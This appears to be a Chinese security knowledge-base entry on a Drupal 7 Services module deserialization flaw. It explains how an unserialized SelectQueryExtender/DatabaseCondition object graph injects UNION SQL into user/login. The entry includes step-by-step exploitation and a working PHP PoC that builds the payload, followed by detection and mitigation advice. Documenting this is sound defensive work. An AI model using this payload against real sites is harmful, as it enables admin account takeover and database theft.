---
id: web-php-deserialization-drupal-services-php-serialized-unserialize-sqli
title: Drupal 7 Services 模块 REST 解析器 application/vnd.php.serialized 直接 unserialize 请求体 → SelectQueryExtender 包 DatabaseCondition 对象使 user/login 的用户名条件 compile 成子查询 SQL：UNION 替换管理员密码哈希登录、读任意库表
type: scenario
domain: web
path: web/php/deserialization
technique: drupal-services-php-serialized-unserialize-sqli
tags:
- php
- drupal
- deserialization
- object-injection
- sqli
- services-module
- union
- auth-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1523
  verified_at: '2026-12-22T10:22:04+08:00'
  notes: 已对照原文核对：ServicesParserPHP 对 application/vnd.php.serialized 请求体直接 unserialize、SelectQueryExtender 包 DatabaseCondition 使 DatabaseCondition::compile 把实现 SelectQueryInterface 的对象当子查询字符串化注入 user/login 用户名条件、UNION 替换管理员密码哈希登录并可回显库表，机制与原文一致；原文无 CVE 编号、无明确版本区间，未设 affected_versions；外部来源名已去除；图片外链未本地化
url: /docs/web/php/deserialization/web-php-deserialization-drupal-services-php-serialized-unserialize-sqli/
draft: false
kb_aliases:
- Drupal Services SQL注入
- ServicesParserPHP unserialize
- application/vnd.php.serialized
- SelectQueryExtender DatabaseCondition
- Drupal 7 对象注入 SQLi
- 反序列化注入 SQL 语句
- Drupal user/login UNION 管理员哈希
---

## 一句话结论

Drupal 7 的 Services 模块 REST 服务器默认注册了 `application/vnd.php.serialized` 请求解析器，`ServicesParserPHP::parse()` 直接对请求体 `unserialize()`；把 `SelectQueryExtender`（`$query` 属性）包住一个 `DatabaseCondition`（`changed=false`、`stringVersion` 可控）作为 `username` 传给 `/user/login`：Drupal 的 `db_select()->condition('base.name', $username)` 在 `DatabaseCondition::compile()` 中把实现 `SelectQueryInterface` 的对象当作子查询，`(string)` 转成可控 SQL 字符串，从而在用户名条件处注入 UNION SELECT（把管理员 `pass` 换成自己的哈希）→ 以管理员登录、读取任意库表。

## 原理

- **Services 模块与格式解析**：Services 模块向外部开放 REST/SOAP/XMLRPC 端点；REST 服务器按请求 `Content-Type`/`Accept` 选解析器（`services/servers/rest_server/includes/ServicesParser.inc` 的 `rest_server_request_parsers()`），默认允许 `application/xml`、`application/json`、`multipart/form-data`、`application/vnd.php.serialized`。最后一种对应 `ServicesParserPHP::parse()`，实现为 `return unserialize($context->getRequestBody());` —— 请求体直接反序列化，没有类白名单。
- **为什么能注入 SQL**：`/user/login` 用 `db_select('users', 'base')->fields(...)->condition('base.name', $username)->execute()` 按用户名查用户。Drupal 的查询条件（`DatabaseCondition::compile()`）允许条件值实现 `SelectQueryInterface`：若是，则调用其 `compile()`，`$placeholders[] = (string) $condition['value']`，把该对象字符串化后拼入 SQL 作为子查询值，且不再参数化（`use_value = FALSE`）。
- **满足三条件的对象图**：
  1. `SelectQueryExtender`（`include/database/select.inc`）是实现 `SelectQueryInterface` 的两个类之一，内部 `$query` 属性（注释说明并不强制类型）可承接任意对象，`compile()` 与 `__toString()` 都转发给 `$this->query`；
  2. `DatabaseCondition`（`includes/database/query.inc`）有 `stringVersion` 属性：`compile()` 后 `changed` 置 false、`stringVersion` 保存编译出的字符串；`__toString()` 在 `changed=false` 时直接返回 `stringVersion`；
  3. 因此 `SelectQueryExtender{query: DatabaseCondition{changed:false, stringVersion:"<任意 SQL>"}}` 作为 `username` 即可让条件字符串变为攻击者控制的 SQL。
- **注入形态**：最终 SQL 形如 `... WHERE (name = 0x3a) UNION SELECT ..., '$S$...自己的哈希' AS pass, ... FROM {users} ORDER BY (uid)`（`0x3a` 即 `:`，用于闭合原条件的左括号），UNION 出的行把 `pass` 换成攻击者已知明文的 Drupal 7 哈希 → 用对应密码即可作为管理员登录；同理可把库中数据（如 `services:<endpoint>:resources` 缓存、管理员原哈希）放进其它列（如 `signature`）回显。

## 触发条件

- 站点启用 Drupal 7 Services 模块且存在 REST endpoint（原文环境路径形如 `/drupal-7.54/<endpoint>/...`）。
- 该 endpoint 使用默认 REST 解析器，`application/vnd.php.serialized` 未被关闭（默认开启）。
- 已知 endpoint 全路径及一个可调用资源（原文 `/user/login`）。
- Drupal 7 核心的 `SelectQueryExtender`/`DatabaseCondition` 类可用。

## 利用步骤

1. 找到 Services REST endpoint（如 `/rest_endpoint`）及 `user/login` 资源路径。
2. 构造 PHP 对象：`SelectQueryExtender{query: DatabaseCondition{changed:false, stringVersion:"0x3a) UNION SELECT ux.uid AS uid, ux.name AS name, '<攻击者密码哈希>' AS pass, ux.mail AS mail, ... FROM {users} ux WHERE ux.uid<>(0"}}`（列顺序对齐 `users` 表）。
3. `serialize(['username' => $query, 'password' => '<对应明文>'])`，POST 到 `<endpoint>/user/login`，`Content-Type: application/vnd.php.serialized`。
4. 若响应返回 `user` 对象（含 `sessid`/`token`）即成功以管理员身份登录；可将某列换成子查询（如 `(SELECT data FROM {cache} WHERE cid='services:<endpoint>:resources')`）回显库中数据。

## PoC

原文 EXP 的 Stage 1 核心（已去掉来源注释）：

```php
class DatabaseCondition{
    protected $conditions = ["#conjunction" => "AND"];
    protected $arguments = [];
    protected $changed = false;
    protected $queryPlaceholderIdentifier = null;
    public $stringVersion = null;
    public function __construct($stringVersion=null){
        $this->stringVersion = $stringVersion;
        if(!isset($stringVersion)){ $this->changed = true; $this->stringVersion = null; }
    }
}
class SelectQueryExtender {
    protected $query = null;
    protected $uniqueIdentifier = 'anything';
    protected $connection;
    protected $placeholder = 0;
    public function __construct($sql){ $this->query = new DatabaseCondition($sql); }
}

$query =
  "0x3a) UNION SELECT ux.uid AS uid, ux.name AS name, '$password_hash' AS pass, " .
  "ux.mail AS mail, ux.theme AS theme, ($sql_cache) AS signature, " .
  "ux.pass AS signature_format, ux.created AS created, ux.access AS access, " .
  "ux.login AS login, ux.status AS status, ux.timezone AS timezone, " .
  "ux.language AS language, ux.picture AS picture, ux.init AS init, " .
  "ux.data AS data FROM {users} ux WHERE ux.uid<>(0";
$data = serialize(['username' => new SelectQueryExtender($query), 'password' => 'ouvreboite']);
// POST /<endpoint>/user/login  Content-Type: application/vnd.php.serialized
```

## 变体与关联

- 同一入口的另一种利用（缓存投毒 RCE）：`web-php-deserialization-drupal-services-cache-poison-endpoint-callback-file-put-contents-rce`。
- 其它 Drupal 反序列化/POP 链：`web-php-deserialization-drupal-cachearray-destruct-cache-form-process-attached-pop-rce`（DrupalCacheArray 二阶链）、`web-php-deserialization-drupal-cve-2017-6920-yaml-php-object-tag-guzzle-fnstream-rce`、`web-php-deserialization-drupal-cve-2019-6340-hal-json-guzzle-fnstream-rce`。
- 通用「登录处 UNION 伪造管理员行」：`web-generic-sqli-login-union-forge-admin-known-md5`（本例是对象注入构造 SQL 的变体）。

## 检测与防御

- 关闭不用的 `application/vnd.php.serialized` 解析器（原文建议：默认开启，不使用时应关闭）。
- 对请求体反序列化加类白名单（`allowed_classes`）或改走 JSON。
- 升级 Services 模块（原文附录指向 SA-CONTRIB-2017-029）。
- 检测：`Content-Type: application/vnd.php.serialized` 请求；body 出现 `SelectQueryExtender`、`DatabaseCondition`、`O:`/`s:` 序列化对象字样；`/user/login` 异常 UNION 查询。

## 局限

- 原文未给 CVE 编号（附录链接为 SA-CONTRIB-2017-029），测试环境 Drupal 7.54；未写明确受影响版本区间，未设 affected_versions。
- 原文图片为外链未本地化（登录成功截图），未能核对。
